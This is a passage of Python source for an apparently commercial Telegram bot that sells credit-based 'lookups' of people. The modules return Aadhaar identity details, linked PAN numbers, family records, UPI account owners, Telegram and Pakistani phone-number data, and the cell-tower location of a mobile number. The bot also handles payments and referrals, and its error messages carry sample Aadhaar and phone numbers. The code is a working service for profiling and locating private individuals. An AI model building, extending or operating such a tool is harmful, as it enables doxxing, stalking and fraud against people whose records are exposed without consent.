                msg_extra = f"\n<i>{html.escape(err)}</i>" if err else "\n<i>Number may not be in the database.</i>"
                await safe_edit_html(loading, f"⚠️ <b>No data found</b> for <code>{html.escape(display_query)}</code>{msg_extra}\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "aadhar":
            c = input_text.replace(" ", "").replace("+", "").replace("-", "")
            display_query = c; title = "AADHAAR INFO"; emoji = "🆔"
            if not c.isdigit() or len(c) != 12:
                await safe_edit_html(loading, "❌ <b>Invalid Aadhaar number.</b>\n\nSend a 12-digit Aadhaar number.")
                return
            r = await async_fetch(build_api_url(get_api_url('aadhar'), c), timeout=25)
            d, err = _safe_parse_json(r)
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                if _is_error_response(d):
                    await safe_edit_html(loading, f"⚠️ <b>No data found</b> for <code>{html.escape(c)}</code>\n<i>{html.escape(_extract_error_msg(d, 'No data found.'))}</i>\n\n<i>No credit was deducted.</i>")
                    return
                for pk in ("data", "result"):
                    if pk in d and isinstance(d[pk], dict):
                        d[pk] = apply_json_add(clean_response_data(d[pk], lookup_type), lookup_type)
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            elif isinstance(d, list): d = clean_response_data(d, lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>No data found</b> for <code>{html.escape(c)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "aadhar_to_pan":
            c = re.sub(r'[^0-9]', '', input_text.strip())
            display_query = c or input_text.strip(); title = "AADHAR TO PAN"; emoji = "🔄"
            if not c.isdigit() or len(c) != 12:
                await safe_edit_html(loading, "❌ <b>Invalid Aadhaar number.</b>\n\nSend a valid 12-digit Aadhaar number (e.g. <code>887396570833</code>).")
                return
            r = await async_fetch(build_api_url(get_api_url('aadhar_to_pan'), c), timeout=25)
            d, err = _safe_parse_json(r)
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                if (d.get("error") or d.get("success") is False or d.get("status") in (False, "error", "fail", "failed")) and not (d.get("data") or d.get("result") or d.get("results") or d.get("name")):
                    err_msg = _extract_error_msg(d, "No details found.")
                    await safe_edit_html(loading, f"⚠️ <b>Not Found</b> for <code>{html.escape(c)}</code>\n<i>{html.escape(err_msg)}</i>\n\n<i>No credit was deducted.</i>")
                    return
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            elif isinstance(d, list):
                d = clean_response_data(d, lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>No data found</b> for <code>{html.escape(c)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "pak":
            c = input_text.replace(" ", "").replace("+", "").replace("-", "")
            display_query = c; title = "PAK NUMBER INFO"; emoji = "🇵🇰"
            if not c or len(c) < 7:
                await safe_edit_html(loading, "❌ <b>Invalid Pakistan number.</b>\n\nExample: <code>03359736848</code>")
                return
            r = await async_fetch(build_api_url(get_api_url('pak'), c), timeout=25)
            d, err = _safe_parse_json(r)
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                if _is_error_response(d):
                    await safe_edit_html(loading, f"⚠️ <b>No data found</b> for <code>{html.escape(c)}</code>\n<i>{html.escape(_extract_error_msg(d, 'No data found.'))}</i>\n\n<i>No credit was deducted.</i>")
                    return
                for pk in ("data", "result"):
                    if pk in d and isinstance(d[pk], dict):
                        d[pk] = apply_json_add(clean_response_data(d[pk], lookup_type), lookup_type)
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            elif isinstance(d, list): d = clean_response_data(d, lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>No data found</b> for <code>{html.escape(c)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "family":
            c = re.sub(r'[^0-9]', '', input_text.strip())
            display_query = c or input_text.strip(); title = "FAMILY INFO"; emoji = "👨‍👩‍👧"
            if not c or len(c) < 8:
                await safe_edit_html(loading, "❌ <b>Invalid Aadhaar / Family ID.</b>\n\nSend a valid 12-digit Aadhaar number (e.g. <code>307049535312</code>).")
                return
            r = await async_fetch(build_api_url(get_api_url('family'), c), timeout=25)
            d, err = _safe_parse_json(r)
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                if _is_error_response(d):
                    await safe_edit_html(loading, f"⚠️ <b>No family data found</b> for <code>{html.escape(c)}</code>\n<i>{html.escape(_extract_error_msg(d, 'No data found.'))}</i>\n\n<i>No credit was deducted.</i>")
                    return
                for pk in ("data", "result"):
                    if pk in d and isinstance(d[pk], dict):
                        d[pk] = apply_json_add(clean_response_data(d[pk], lookup_type), lookup_type)
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            elif isinstance(d, list): d = clean_response_data(d, lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>No family data found</b> for <code>{html.escape(c)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "upi":
            raw_upi = input_text.strip()
            display_query = raw_upi; title = "UPI INFO"; emoji = "💸"
            is_vpa = "@" in raw_upi
            digits_only = re.sub(r'[^0-9]', '', raw_upi)
            is_phone = (not is_vpa) and bool(re.fullmatch(r'[\+\s\-()0-9]+', raw_upi)) and len(digits_only) >= 10
            if not is_vpa and not is_phone:
                await safe_edit_html(loading, "❌ <b>Invalid UPI input.</b>\n\nSend a 10-digit mobile number (e.g. <code>6264521406</code>) or UPI ID (e.g. <code>user@upi</code>).")
                return
            mode = prefix_modes.get("upi", "without_91")
            c = raw_upi if is_vpa else normalize_phone(raw_upi, mode)
            display_query = c
            api_tmpl = get_api_url('upi')
            r = await async_fetch(build_api_url(api_tmpl, c), timeout=25)
            d, err = _safe_parse_json(r)
            if is_phone and (d is None or not _has_real_data(d)):
                alt = normalize_phone(raw_upi, "with_91" if mode == "without_91" else "without_91")
                if alt and alt != c:
                    r2 = await async_fetch(build_api_url(api_tmpl, alt), timeout=25)
                    d2, err2 = _safe_parse_json(r2)
                    if d2 is not None and _has_real_data(d2):
                        d = d2; err = None; display_query = alt
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                verif = d.get("verification", {})
                if isinstance(verif, dict) and verif.get("validVpa") is False:
                    await safe_edit_html(loading, f"⚠️ <b>UPI Not Found / Invalid</b> for <code>{html.escape(display_query)}</code>\n\n<i>No credit was deducted.</i>")
                    return
                if (d.get("error") or d.get("success") is False or d.get("status") in (False, "error", "fail", "failed")) and not (d.get("verification") or d.get("data") or d.get("result") or d.get("results")):
                    err_msg = _extract_error_msg(d, "UPI lookup failed.")
                    await safe_edit_html(loading, f"⚠️ <b>UPI Not Found</b> for <code>{html.escape(display_query)}</code>\n<i>{html.escape(err_msg)}</i>\n\n<i>No credit was deducted.</i>")
                    return
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            elif isinstance(d, list):
                d = clean_response_data(d, lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>No UPI data found</b> for <code>{html.escape(display_query)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "tg":
            c = input_text.strip().lstrip("@")
            display_query = f"{c} ({'ID' if c.isdigit() else 'Username'})"; title = "TELEGRAM OSINT"; emoji = "✈️"
            if not c:
                await safe_edit_html(loading, "❌ <b>Send a Telegram ID or username.</b>")
                return
            if c in RESTRICTED_IDS:
                await safe_edit_html(loading, "🚫 <b>This ID is restricted.</b>")
                return
            r = await async_fetch(build_api_url(get_api_url('tg'), c), timeout=25)
            d, err = _safe_parse_json(r)
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                if _is_error_response(d):
                    await safe_edit_html(loading, f"⚠️ <b>No data found</b> for <code>{html.escape(c)}</code>\n<i>{html.escape(_extract_error_msg(d, 'No data found.'))}</i>\n\n<i>No credit was deducted.</i>")
                    return
                for pk in ("data", "result"):
                    if pk in d and isinstance(d[pk], dict):
                        d[pk] = apply_json_add(clean_response_data(d[pk], lookup_type), lookup_type)
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            elif isinstance(d, list): d = clean_response_data(d, lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>No data found</b> for <code>{html.escape(c)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "ip":
            c = input_text.strip()
            display_query = c; title = "IP GEOLOCATION"; emoji = "🌍"
            if not c:
                await safe_edit_html(loading, "❌ <b>Send a valid IP or domain.</b>")
                return
            ip_api_tmpl = get_api_url('ip')
            if "ip-api.com" in ip_api_tmpl.lower():
                ip_url = f"{ip_api_tmpl}{quote(c, safe='.:-')}?fields=status,message,country,countryCode,regionName,city,zip,lat,lon,timezone,isp,org,as,query"
            else:
                ip_url = build_api_url(ip_api_tmpl, c)
            r = await async_fetch(ip_url, timeout=20)
            d, err = _safe_parse_json(r)
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                if _is_error_response(d) or d.get("status") == "fail":
                    msg = _extract_error_msg(d, "Lookup failed")
                    await safe_edit_html(loading, f"⚠️ <b>Invalid IP / Domain</b>: <code>{html.escape(c)}</code>\n<i>{html.escape(msg)}</i>\n\n<i>No credit was deducted.</i>")
                    return
                for pk in ("data", "result"):
                    if pk in d and isinstance(d[pk], dict):
                        d[pk] = apply_json_add(clean_response_data(d[pk], lookup_type), lookup_type)
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>No data found</b> for <code>{html.escape(c)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "instagram":
            c = input_text.strip().lstrip("@")
            display_query = f"@{c}"; title = "INSTAGRAM PROFILE"; emoji = "📸"
            if not c:
                await safe_edit_html(loading, "❌ <b>Username required.</b>")
                return
            r = await async_fetch(build_api_url(get_api_url('instagram'), c), timeout=25)
            d, err = _safe_parse_json(r)
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                if _is_error_response(d):
                    msg = _extract_error_msg(d, "Profile not found.")
                    await safe_edit_html(loading, f"⚠️ <b>Profile not found</b> for <code>@{html.escape(c)}</code>\n<i>{html.escape(msg)}</i>\n\n<i>No credit was deducted.</i>")
                    return
                for pk in ("data", "result"):
                    if pk in d and isinstance(d[pk], dict):
                        d[pk] = apply_json_add(clean_response_data(d[pk], lookup_type), lookup_type)
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            elif isinstance(d, list): d = clean_response_data(d, lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>Profile not found</b> for <code>@{html.escape(c)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "gst":
            c = input_text.strip().upper()
            display_query = c; title = "GST INFO"; emoji = "🏢"
            if not c:
                await safe_edit_html(loading, "❌ <b>GSTIN required.</b>")
                return
            r = await async_fetch(build_api_url(get_api_url('gst'), c), timeout=25)
            d, err = _safe_parse_json(r)
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                if d.get("success") is False or d.get("status") in (False, "error", "fail", "failed"):
                    msg = _extract_error_msg(d, "GST not found.")
                    await safe_edit_html(loading, f"⚠️ <b>GST not found</b> for <code>{html.escape(c)}</code>\n<i>{html.escape(msg)}</i>\n\n<i>No credit was deducted.</i>")
                    return
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            elif isinstance(d, list): d = clean_response_data(d, lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>GST not found</b> for <code>{html.escape(c)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "pan_to_gst":
            c = input_text.strip().upper()
            display_query = c; title = "PAN TO GST"; emoji = "🧾"
            if len(c) != 10:
                await safe_edit_html(loading, "❌ <b>Invalid PAN.</b> Send a 10-character PAN.")
                return
            r = await async_fetch(build_api_url(get_api_url('pan_to_gst'), c), timeout=30)
            d, err = _safe_parse_json(r)
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                if d.get("success") is False or d.get("status") in (False, "error", "fail", "failed"):
                    msg = _extract_error_msg(d, "No GST records found for this PAN.")
                    await safe_edit_html(loading, f"⚠️ <b>PAN to GST Not Found</b> for <code>{html.escape(c)}</code>\n<i>{html.escape(msg)}</i>\n\n<i>No credit was deducted.</i>")
                    return
                if "data" in d and isinstance(d["data"], dict):
                    d["data"] = apply_json_add(clean_response_data(d["data"], lookup_type), lookup_type)
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>No GST records found</b> for <code>{html.escape(c)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "ifsc":
            c = input_text.strip().upper()
            display_query = c; title = "IFSC BANK INFO"; emoji = "🏦"
            if len(c) != 11:
                await safe_edit_html(loading, "❌ <b>Invalid IFSC.</b> Send an 11-character IFSC code.")
                return
            r = await async_fetch(build_api_url(get_api_url('ifsc'), c), timeout=25)
            d, err = _safe_parse_json(r)
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                if _is_error_response(d):
                    msg = _extract_error_msg(d, "No bank branch found.")
                    await safe_edit_html(loading, f"⚠️ <b>IFSC Not Found</b> for <code>{html.escape(c)}</code>\n<i>{html.escape(msg)}</i>\n\n<i>No credit was deducted.</i>")
                    return
                for pk in ("data", "result"):
                    if pk in d and isinstance(d[pk], dict):
                        d[pk] = apply_json_add(clean_response_data(d[pk], lookup_type), lookup_type)
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>No bank branch found</b> for <code>{html.escape(c)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "pincode":
            c = re.sub(r'[^0-9]', '', input_text.strip())
            display_query = c or input_text.strip(); title = "PINCODE INFO"; emoji = "📮"
            if not c.isdigit() or len(c) != 6:
                await safe_edit_html(loading, "❌ <b>Invalid Pincode.</b> Send a 6-digit Indian pincode (e.g. <code>110001</code>).")
                return
            r = await async_fetch(build_api_url(get_api_url('pincode'), c), timeout=25)
            d, err = _safe_parse_json(r)
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                if _is_error_response(d):
                    msg = _extract_error_msg(d, "No pincode details found.")
                    await safe_edit_html(loading, f"⚠️ <b>Pincode Not Found</b> for <code>{html.escape(c)}</code>\n<i>{html.escape(msg)}</i>\n\n<i>No credit was deducted.</i>")
                    return
                for pk in ("data", "result"):
                    if pk in d and isinstance(d[pk], dict):
                        d[pk] = apply_json_add(clean_response_data(d[pk], lookup_type), lookup_type)
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            elif isinstance(d, list):
                d = clean_response_data(d, lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>No pincode details found</b> for <code>{html.escape(c)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "tower":
            mode = prefix_modes.get("tower", "with_91")
            c = normalize_phone(input_text, mode)
            display_query = c or input_text.strip(); title = "CALL TOWER LOCATION"; emoji = "📡"
            if not c or len(c) < 10:
                await safe_edit_html(loading, "❌ <b>Invalid mobile number.</b>")
                return
            api_tmpl = get_api_url('tower')
            r = await async_fetch(build_api_url(api_tmpl, c), timeout=25)
            d, err = _safe_parse_json(r)
            if isinstance(d, dict):
                if "fields" in d and isinstance(d["fields"], dict):
                    d["fields"] = apply_json_add(clean_response_data(d["fields"], lookup_type), lookup_type)
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            if d is None or not _has_real_data(d):
                alt = normalize_phone(input_text, "without_91" if mode == "with_91" else "with_91")
                if alt and alt != c:
                    r2 = await async_fetch(build_api_url(api_tmpl, alt), timeout=25)
                    d2, _ = _safe_parse_json(r2)
                    if isinstance(d2, dict):
                        d2 = apply_json_add(clean_response_data(d2, lookup_type), lookup_type)
                        if _has_real_data(d2):
                            d = d2; display_query = alt
            if d is None or not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>No tower data found</b> for <code>{html.escape(display_query)}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type == "rc_pdf":
            c = input_text.strip().upper().replace(" ", "")
            if not c:
                await safe_edit_html(loading, "❌ <b>RC number required.</b>")
                return
            url = build_api_url(get_api_url('rc_pdf'), c)
            session = await get_aio_session()
            try:
                async with session.get(url, timeout=aiohttp.ClientTimeout(total=30)) as r:
                    if r.status != 200:
                        await safe_edit_html(loading, f"⚠️ <b>API Error:</b> HTTP <code>{r.status}</code>\n\n<i>No credit was deducted.</i>")
                        return
                    content = await r.read(); ct = r.headers.get("Content-Type", "").lower()
                if not content or len(content) < 64:
                    await safe_edit_html(loading, f"⚠️ <b>RC report not available</b> for <code>{html.escape(c)}</code>\n\n<i>No credit was deducted.</i>")
                    return
                credit_line = ""
                if not is_perm:
                    remove_credits(uid, 1)
                    credit_line = f"\n💳 <b>Credit:</b> <code>-1</code>  •  <b>Balance:</b> <code>{get_credits(uid)}</code>"
                try: await loading.delete()
                except Exception: pass
                cleanup_rc_cache()
                cache_id = f"{uid}_{int(time.time())}_{c}"
                with RC_CACHE_LOCK:
                    RC_CACHE[cache_id] = {"content": content, "rc": c, "user_id": uid, "created": time.time(), "content_type": ct}
                dl_kb = InlineKeyboardMarkup([[
                    InlineKeyboardButton("📥 Download Image", callback_data=f"rcdl_img:{cache_id}"),
                    InlineKeyboardButton("📥 Download PDF", callback_data=f"rcdl_pdf:{cache_id}")]])
                caption_text = (
                    f"╭───────────────────────╮\n"
                    f"│ 📄 <b>RC REPORT READY</b>\n"
                    f"╰───────────────────────╯\n"
                    f"🎯 <b>RC Number:</b> <code>{html.escape(c)}</code>{credit_line}\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"✅ Report generated successfully!\n"
                    f"📥 Use the buttons below to download."
                    f"{powered_by_html(prefix=chr(10)*2)}"
                )
                is_pdf = content[:4] == b"%PDF" or "pdf" in ct
                is_img = (not is_pdf) and (content[:3] in (b"\xff\xd8\xff", b"\x89PN") or "image" in ct)
                if is_pdf:
                    fd = io.BytesIO(content); fd.name = f"RC_{c}.pdf"
                    await update.message.reply_document(document=fd, caption=caption_text, parse_mode="HTML", reply_markup=dl_kb)
                elif is_img:
                    fd = io.BytesIO(content); fd.name = f"RC_{c}.jpg"
                    try:
                        await update.message.reply_photo(photo=fd, caption=caption_text, parse_mode="HTML", reply_markup=dl_kb)
                    except Exception:
                        fd.seek(0); fd.name = f"RC_{c}.jpg"
                        await update.message.reply_document(document=fd, caption=caption_text, parse_mode="HTML", reply_markup=dl_kb)
                else:
                    fd = io.BytesIO(content); fd.name = f"RC_{c}.bin"
                    await update.message.reply_document(document=fd, caption=caption_text, parse_mode="HTML", reply_markup=dl_kb)
                log_query(user_id, user.first_name, "rc_pdf", c); return
            except Exception as e:
                await safe_edit_html(loading, f"⚠️ <b>Error:</b> <code>{html.escape(str(e))}</code>\n\n<i>No credit was deducted.</i>")
                return

        elif lookup_type.startswith("custom_"):
            bn = lookup_type[7:]; cb = load_custom_buttons()
            display_query = input_text.strip(); title = bn.upper(); emoji = "⚙️"
            if bn not in cb:
                await safe_edit_html(loading, "❌ <b>Module not found.</b>")
                return
            api = get_api_url(lookup_type)
            if not api:
                await safe_edit_html(loading, f"ℹ️ <b>{html.escape(bn)}</b> — No API configured.")
                return
            r = await async_fetch(build_api_url(api, input_text.strip()), timeout=25)
            d, err = _safe_parse_json(r)
            if err:
                await safe_edit_html(loading, f"⚠️ <b>Lookup Failed</b>\n<i>{html.escape(err)}</i>\n\n<i>No credit was deducted.</i>")
                return
            if isinstance(d, dict):
                if _is_error_response(d):
                    await safe_edit_html(loading, f"⚠️ <b>No data found</b> for <code>{html.escape(display_query)}</code>\n<i>{html.escape(_extract_error_msg(d, 'No data found.'))}</i>\n\n<i>No credit was deducted.</i>")
                    return
                for pk in ("data", "result"):
                    if pk in d and isinstance(d[pk], dict):
                        d[pk] = apply_json_add(clean_response_data(d[pk], lookup_type), lookup_type)
                d = apply_json_add(clean_response_data(d, lookup_type), lookup_type)
            elif isinstance(d, list): d = clean_response_data(d, lookup_type)
            if not _has_real_data(d):
                await safe_edit_html(loading, f"⚠️ <b>No data found</b> for <code>{html.escape(display_query)}</code>\n\n<i>No credit was deducted.</i>")
                return
        else:
            await safe_edit_html(loading, "⚠️ <b>Unknown lookup module.</b>")
            return
    except Exception as e:
        logger.error(f"perform_lookup({lookup_type}) error: {e}")
        await safe_edit_html(loading, f"⚠️ <b>Error:</b> <code>{html.escape(str(e))}</code>\n\n<i>No credit was deducted.</i>")
        return

    # Deduct credit ONLY after verified real data is ready
    credit_used = False; credits_left = None
    if not is_perm:
        remove_credits(uid, 1)
        credit_used = True
        credits_left = get_credits(uid)

    add_words = []
    gw = get_button_add_word("__global__")
    bw = get_button_add_word(lookup_type)
    if gw: add_words.append(("📢", gw))
    if bw: add_words.append(("📌", bw))

    log_query(user_id, user.first_name, lookup_type, input_text)
    card_html = format_data_card_html(
        d, title=title, query=display_query, emoji=emoji,
        credit_used=credit_used, credits_left=credits_left, add_words=add_words
    )

    if len(card_html) > 3950:
        rep_name = "osint_search" if lookup_type == "vehicle2" else lookup_type
        plain_rep = format_data_plain_text(d, title=title, query=display_query)
        fd = io.BytesIO(plain_rep.encode('utf-8'))
        fd.name = f"{rep_name}_{re.sub(r'[^A-Za-z0-9]+', '_', str(display_query))[:20]}.txt"
        cap_parts = [
            f"{emoji} <b>{html.escape(title)}</b>",
            f"🎯 <b>Query:</b> <code>{html.escape(str(display_query))}</code>",
        ]
        if credit_used and credits_left is not None:
            cap_parts.append(f"💳 <b>Credit:</b> <code>-1</code>  •  <b>Balance:</b> <code>{credits_left}</code>")
        cap_parts.append("\n📄 <i>Full report attached below (data exceeds message limit).</i>")
        pb = powered_by_html(prefix="\n")
        if pb: cap_parts.append(pb)
        try: await loading.delete()
        except Exception: pass
        await update.message.reply_document(document=fd, caption="\n".join(cap_parts), parse_mode="HTML")
    else:
        await safe_edit_html(loading, card_html)

# ==================== RC DOWNLOAD ====================
async def rc_download_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; uid = q.from_user.id; data = q.data
    if not data.startswith("rcdl_"): return
    if not await enforce_force_join_callback(q, context): return
    parts = data.split(":", 1)
    if len(parts) != 2: await q.answer("❌ Invalid", show_alert=True); return
    action = parts[0]; cache_id = parts[1]
    entry = RC_CACHE.get(cache_id)
    if not entry: await q.answer("⚠️ File expired.", show_alert=True); return
    if entry["user_id"] != uid: await q.answer("🚫 Not yours.", show_alert=True); return
    content = entry["content"]; c = entry["rc"]; ct = entry.get("content_type", "").lower()
    is_pdf = content[:4] == b"%PDF" or "pdf" in ct
    is_img = (not is_pdf) and (content[:3] in (b"\xff\xd8\xff", b"\x89PN") or "image" in ct)
    await q.answer("📤 Preparing...")
    try:
        if action == "rcdl_pdf":
            if is_pdf:
                fd = io.BytesIO(content); fd.name = f"RC_{c}.pdf"
                await context.bot.send_document(chat_id=uid, document=fd, caption=f"📄 **RC PDF** `{c}`{powered_by_text()}", parse_mode="Markdown")
            elif is_img and HAS_PIL:
                try:
                    img = PILImage.open(io.BytesIO(content))
                    if img.mode in ("RGBA", "P", "LA"): img = img.convert("RGB")
                    pdf_buf = io.BytesIO(); img.save(pdf_buf, "PDF", resolution=100.0); pdf_buf.seek(0); pdf_buf.name = f"RC_{c}.pdf"
                    await context.bot.send_document(chat_id=uid, document=pdf_buf, caption=f"📄 **RC PDF** `{c}`{powered_by_text()}", parse_mode="Markdown")
                except Exception as e: await q.message.reply_text(f"⚠️ PDF convert failed: `{e}`", parse_mode="Markdown")
            else:
                fd = io.BytesIO(content); fd.name = f"RC_{c}.pdf"
                await context.bot.send_document(chat_id=uid, document=fd, caption=f"📄 **RC Report** `{c}`{powered_by_text()}", parse_mode="Markdown")
        elif action == "rcdl_img":
            if is_img:
                fd = io.BytesIO(content); fd.name = f"RC_{c}.jpg"
                try: await context.bot.send_photo(chat_id=uid, photo=fd, caption=f"🖼️ **RC Image** `{c}`{powered_by_text()}", parse_mode="Markdown")
                except:
                    fd.seek(0); fd.name = f"RC_{c}.jpg"
                    await context.bot.send_document(chat_id=uid, document=fd, caption=f"🖼️ **RC Image** `{c}`{powered_by_text()}", parse_mode="Markdown")
            else:
                fd = io.BytesIO(content); fd.name = f"RC_{c}.jpg"
                await context.bot.send_document(chat_id=uid, document=fd, caption=f"🖼️ **RC File** `{c}`\n_(PDF format)_{powered_by_text()}", parse_mode="Markdown")
    except Exception as e:
        try: await q.message.reply_text(f"⚠️ Error: `{e}`", parse_mode="Markdown")
        except: pass

# ==================== I PAID ====================
async def ipaid_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; uid = q.from_user.id; user = q.from_user
    if not await enforce_force_join_callback(q, context): return
    await q.answer("✅ Request sent!")
    track_user(user)
    p = load_pending()
    if uid not in p: p.add(uid); save_pending(p)
    add_premium_pending(uid, user.username, user.full_name)

    cfg = load_config()
    owner_uname = cfg.get("owner_username", "Skyler7565").lstrip("@")
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton(f"💬 Contact Owner (@{owner_uname})", url=f"https://t.me/{owner_uname}")],
        [InlineKeyboardButton("👤 My Profile", callback_data="my_profile_user")]
    ])
    await q.edit_message_text(
        "✅ **PAYMENT REQUEST SENT!**\n━━━━━━━━━━━━━━━━━━━━━━\n\n"
        "Your payment request has been submitted.\n\n"
        "⏳ **Status:** Pending Verification\n"
        "🔔 **Admin will verify shortly**\n\n"
        "📌 **Next Steps:**\n"
        "• Owner will review your request\n"
        "• You'll be notified once approved\n"
        "• For urgent help, contact any owner\n\n"
        "👇 **Click below to contact owner:**",
        parse_mode="Markdown", reply_markup=kb)

async def my_profile_user_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; uid = q.from_user.id
    if not await enforce_force_join_callback(q, context): return
    await q.answer()
    a_info = load_approvals().get(str(uid), {})
    exp_txt = ""
    if a_info.get("expires"): exp_txt = f"\n⏰ Expires: `{to_ist_str(a_info['expires'])}`"
    elif a_info.get("duration_days", 0) == 0 and a_info.get("approved"): exp_txt = "\n⏰ Permanent"
    status = "✅ Approved" if is_user_approved(uid) else "⏳ Pending"
    credits = get_credits(uid)
    refs = load_referrals().get(str(uid), [])
    await q.edit_message_text(
        f"👤 **MY PROFILE**\n━━━━━━━━━━━━━━━━━━━━━━\n🆔 `{uid}`\n📛 {q.from_user.full_name}\n"
        f"🌐 @{q.from_user.username or 'N/A'}\n📊 {status}{exp_txt}\n\n"
        f"🔥 **💳 Credits: `{credits}`** 🔥\n"
        f"🔗 Referrals: `{len(refs)}`",
        parse_mode="Markdown")

async def show_referral_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; uid = q.from_user.id
    if not await enforce_force_join_callback(q, context): return
    await q.answer()
    try:
        bot_info = await context.bot.get_me()
        bot_username = bot_info.username
    except:
        bot_username = "YourBot"
    ref_link = f"https://t.me/{bot_username}?start=ref_{uid}"
    ref_credits = get_referral_credits()
    refs = load_referrals()
    my_refs = refs.get(str(uid), [])
    ref_count = len(my_refs)

    msg = ("🔗 **REFER & EARN** 🔗\n"
           "━━━━━━━━━━━━━━━━━━━━━━\n\n"
           f"🎁 **Earn `{ref_credits}` credits per successful referral!**\n\n"
           "📌 **How it works:**\n"
           "1️⃣ Share your referral link with friends\n"
           "2️⃣ They start the bot using your link\n"
           f"3️⃣ You instantly get `{ref_credits}` credits! 🎉\n\n"
           "━━━━━━━━━━━━━━━━━━━━━━\n"
           f"👥 **Your Referrals:** `{ref_count}`\n"
           f"💳 **Total Credits Earned:** `{ref_count * ref_credits}`\n"
           "━━━━━━━━━━━━━━━━━━━━━━\n\n"
           "📤 **Your Referral Link:**\n"
           f"`{ref_link}`\n\n"
           "💡 _No approval or credits required to use referrals!_")
    share_url = f"https://t.me/share/url?url={ref_link}&text=Join%20this%20bot!"
    kb = InlineKeyboardMarkup([[InlineKeyboardButton("📤 Share Link", url=share_url)]])
    await q.edit_message_text(msg, parse_mode="Markdown", reply_markup=kb, disable_web_page_preview=True)

async def show_ref_link_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; uid = q.from_user.id
